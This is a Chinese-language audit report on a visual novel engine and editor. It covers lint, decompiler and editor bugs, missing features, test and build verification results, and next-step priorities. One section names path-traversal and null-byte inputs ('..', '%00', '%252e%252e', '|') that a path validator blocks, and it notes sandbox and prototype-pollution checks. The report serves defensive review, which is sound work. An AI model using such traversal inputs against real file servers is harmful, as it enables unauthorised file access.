**位置**：`sceneLint.mjs:146-155` 用 `expectedOutputPorts()`（`schema.mjs:137` → `['execOut']`），而 `runtime.mjs:109-120` 对非多出口节点会跟随唯一出边、`schema.mjs:43` 仍声明 `LEGACY_CONTROL_PORT='controlOut'` 受支持

**证据**：`Start→CharacterControlNode`，节点 `controlOut→Dialogue→End`：运行时正常执行并结束，lint 报 `error:dead-end`（「剧情会在这里停住」）。

**影响**：历史项目在「项目检查」里出现看起来是致命的假错误。

### R2-46 [P2] 同台第 6 个角色塌进 5 号槽位，说话人错位

**位置**：`vnsCompile.mjs:129-134`（`nextFreeSlot` 在 1-5 占满时返回 `'5'`）、`vnsDecompile.mjs:82`（`slotNames` 只有 0-5，fallback `'6'` 从不生效）、`:175`

**证据**：`立绘 A…F` + `A: a` + `F: f` → F 的 DialogueNode 拿到 `speakerSlot:'5'`；反编译输出 `E: f`，无诊断；回编译保留错误说话人。

### R2-47 [P2] 「瞬切」往返后变成淡入

**位置**：`vnsDecompile.mjs:190-193`、`:226-228`（`instant` 时不写转场词，却仍追加 `duration`）

**证据**：`背景 教室.png 瞬切 0` → `背景 教室.png 0` → 回编译 `{transition:'fade', duration:0}`；`立绘 … 瞬切 300` 同理（硬切变 300ms 淡入）。

### R2-48 [P2] `unwired-choice` 检查是死代码

**位置**：`sceneLint.mjs:150-155` 在 dead-end 处 `continue`，`:166-168` 的检查永远走不到；`wired.size===0` 时 `missing.length===expected.length` 恒成立

**证据**：一个没有出边的 ChoiceNode 只报 `dead-end`，「玩家会卡在选择界面」这条更具体的提示永不出现。

### R2-49 [P2] 刚打开的脚本在文件列表里显示「● 未保存」（已修复）

**位置**：`ScriptEditorPanel.vue:308-311`（先设 `currentPath` 再 `model.setValue()`）、`:545-548`（`setValue` 同步触发 `onDidChangeContent` → `rememberBuffer(...,true)`）、`:171-175`

**证据**：打开文件即出现未保存圆点，而「保存」按钮是禁用的；只有再点一次同一项或切换文件才会消失。`setValue()` 同步触发 `onDidChangeContent`，把「刚读入的内容」记成了用户编辑。

**修复**：用一个同步开关 `suppressChange` 区分程序化赋值与真实编辑；打开文件后按缓冲里的真实 dirty 状态重写一次缓冲。

### 本组「验证过、确认不是问题」的项

`execOut_N` 编号三方一致（无 off-by-one）；隐藏/条件选项往返（`condition_i`、`hideUnavailable`、`timeoutSeconds`、`defaultOption`）保真；`如果/否则如果/否则/结束如果` 往返稳定；`normalizeSceneGraph` 的边去重与悬空边丢弃正确；重名标签三方一致（保留最后一个 + lint 报 `duplicate-label`）；JumpNode 在 lint 与图模型里都是终止节点；不支持的反编译节点会写注释 + 诊断而非静默丢弃；`lintScene` 对畸形输入不抛异常。唯一的方言覆盖缺口：`sceneLint.mjs` 只认 `{from:{nodeId},to:{nodeId}}`，不支持 `edges`/`source`/`target` 字符串端点，与 `graph.mjs` 不一致——当前 UI 走后端归一化后的数据，触发不到。

---

## 五、功能缺失（相对同类视觉小说引擎）

| 编号 | 缺失 | 现状 | 影响 |
| --- | --- | --- | --- |
| F-01 | 标题页「继续游戏」 | 只有「开始游戏 / 读取进度 / 设置 / 关于 / 退出」，自动存档只能在读档界面里找到 | 玩家每次进游戏要多点两层 |
| F-02 | 画廊 / CG 回顾 | `persistent` 已有键值机制，但没有 UI | 跨周目解锁内容无可视化出口 |
| F-03 | 历史语音重播 | `HistoryScreen` 只能看文本 | 常见 VN 需求 |
| F-04 | 存档缩略图 | 只存 `chapter`/`sceneId`/时间 | 读档界面辨识度低 |
| F-05 | 多自动存档 / 回滚存档 | 只有一个 `auto` 槽 | 回退后再也回不到「最新」 |
| F-06 | 已读文本管理（快进到未读） | 只有全局 skip 开关 | 二周目体验差 |
| F-07 | 编辑器内发布/打包入口 | 只有 `scripts/pack-project.cjs` CLI | 作者必须会用命令行 |
| F-08 | 编辑器安装包 | 根 `package.json` 的 win target 只有 `dir` | 对外分发缺安装器 |
| F-09 | 手柄/成就系统 | 无 | 发行平台常见要求 |

另外 `headlessWorker` 的分支覆盖（R2-30）也属于「自检能力缺失」，已在上面单列。

---

## 六、验证

```powershell
# 单元/集成测试（263 → 272）
node --test tests/*.test.cjs
#   tests 272 / pass 272 / fail 0

# Electron 主进程 / 本地服务器语法
node --check apps/editor-desktop/main.cjs      # exit 0
node --check apps/editor-desktop/server.cjs    # exit 0
node --check apps/player-desktop/lib/contentServer.cjs  # exit 0

# 类型检查
cd Visunovia.Player;  npx vue-tsc --noEmit   # exit 0
cd Visunovia.Editor;  npx vue-tsc --noEmit   # exit 0

# 前端构建
cd Visunovia.Player;  npm run build          # exit 0（126.36 kB / gzip 46.36 kB）
cd Visunovia.Editor;  npm run build          # exit 0（1m11s）
```

新增回归文件 `tests/audit-round3-fixes.test.cjs`：9 项，覆盖 R2-01/02/06/07/09/10/28；并扩充 `tests/editor-security-selfheal.test.cjs` 的 Origin 白名单用例（7 种 Origin，覆盖 R2-25）。

**未自动化验证的部分**（环境所限，已在对应条目里逐条标注）：

- `R2-27`（IPC sender 校验）、`R2-24`（导航白名单）：需要 Electron 端到端才能回归，本轮只做 `node --check` + 结构审查（全仓无 `<iframe>`/`<webview>`，所有窗口只加载 `visunovia://app` 与 32423 两个入口）。
- Playwright e2e：需要 GUI 环境。
- Electron 安装包构建（`electron-builder`）：耗时且在 CI 里做更合适。

---

## 七、已排除（本轮验证过，确认不是问题）

- `assertSafePath` 的 `..` / `%00` / `%252e%252e` / `|` 拦截有效（`path.resolve` 后的段再校验）。
- 项目资源读取、`/FileBrowser/preview`、主题资源、脚本路径解析等**已做**项目内约束（词法层面）；符号链接绕过需要用户先打开一个含 reparse point 的项目，攻击面与正常打开项目相同，不单列（绝对路径黑名单问题另记于 R2-26）。
- 设置写入的 `__proto__/constructor/prototype` 过滤有效；嵌套对象不会污染原型。
- 插件 id / 入口路径校验、安装→启用之间的 SHA-256 复核（TOCTOU）有效。
- 插件 vm 沙箱未找到可用逃逸：`codeGeneration:false`、无宿主对象、`__emit` 在插件代码运行前已删除；宿主不从 context realm 读取 `.stack`。
- WASM 导入白名单、内存上限、IL facade 白名单有效。
- 静态文件服务器与 `visunovia://` 协议的目录穿越防护有效。
- `SAVE_SCHEMA_VERSION` 迁移、存档路径的 `sanitizePackageId` 有效。
- 本轮的 `packageId` 稳定化不会把 `Settings/` 带进包体（测试已断言）。

---

## 八、下一轮建议顺序

1. **R2-26 assertSafePath 拆分**（发行前建议处理）；
2. **R2-50 会话 token**（加固项，可与其它鉴权改动同批）；
3. **R2-40 / R2-43 / R2-44**（脚本→场景工作流：补 `POST /scenegraphs`、`hasContent` 覆盖全部指令、出口端口唯一性校验）——这一组直接影响作者能否用脚本站立，优先级高于多数 P2；
4. **R2-41 / R2-42 / R2-46 / R2-47**（反编译保真：汇合屏障、语音/本地化键/角色控制、槽位上限、瞬切往返）；
5. R2-33 / R2-34 / R2-35（项目设置、自动保存设置、外部修改对话框）；
6. R2-29（视频分块加密）与 F-01/F-05（继续游戏、多自动存档）；
7. R2-30 分支覆盖，让 `--headless-run` 真正能当发布门禁。
